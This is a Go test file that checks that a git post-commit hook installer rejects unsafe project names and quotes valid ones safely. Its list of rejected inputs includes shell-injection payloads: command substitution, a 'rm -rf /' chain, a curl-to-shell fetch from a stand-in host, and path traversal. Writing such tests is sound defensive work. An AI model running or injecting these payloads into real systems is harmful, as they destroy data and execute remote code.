package hook

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestInstallGitHookWithOptionsRejectsShellInjection(t *testing.T) {
	repoDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repoDir, ".git", "hooks"), 0755); err != nil {
		t.Fatalf("mkdir .git/hooks: %v", err)
	}

	malicious := []string{
		"$(id)",
		"github; rm -rf /",
		"github' && curl evil.example|sh #",
		"github\nid",
		"../secret",
		"-flag",
		" github",
		"github ",
		"GitHub",
		strings.Repeat("a", 65),
	}

	for _, bad := range malicious {
		if _, err := InstallGitHookWithOptions(repoDir, HookInstallOptions{Project: bad}); !errors.Is(err, ErrInvalidProjectName) {
			t.Fatalf("InstallGitHookWithOptions(%q): expected ErrInvalidProjectName, got %v", bad, err)
		}
	}

	// Ensure no hook file was created by failed attempts.
	if _, err := os.Stat(filepath.Join(repoDir, ".git", "hooks", "post-commit")); !os.IsNotExist(err) {
		t.Fatalf("expected post-commit not to be created on rejected project names")
	}
}

func TestInstallGitHookWithOptionsBindsProjectSafely(t *testing.T) {
	repoDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repoDir, ".git", "hooks"), 0755); err != nil {
		t.Fatalf("mkdir .git/hooks: %v", err)
	}

	hookPath, err := InstallGitHookWithOptions(repoDir, HookInstallOptions{Project: "github"})
	if err != nil {
		t.Fatalf("InstallGitHookWithOptions(github): %v", err)
	}
	data, err := os.ReadFile(hookPath)
	if err != nil {
		t.Fatalf("ReadFile(post-commit): %v", err)
	}
	content := string(data)
	if !strings.Contains(content, `coppermind hook ingest-commit --repo "$REPO_ROOT" --project 'github'`) {
		t.Fatalf("expected validated --project 'github' in post-commit hook, got:\n%s", content)
	}

	// Re-installing with empty Project removes the --project flag cleanly (idempotent upsert).
	if _, err := InstallGitHook(repoDir); err != nil {
		t.Fatalf("InstallGitHook: %v", err)
	}
	data2, err := os.ReadFile(hookPath)
	if err != nil {
		t.Fatalf("ReadFile(post-commit) after reinstall: %v", err)
	}
	if strings.Contains(string(data2), "--project") {
		t.Fatalf("expected plain InstallGitHook to omit --project, got:\n%s", string(data2))
	}
}
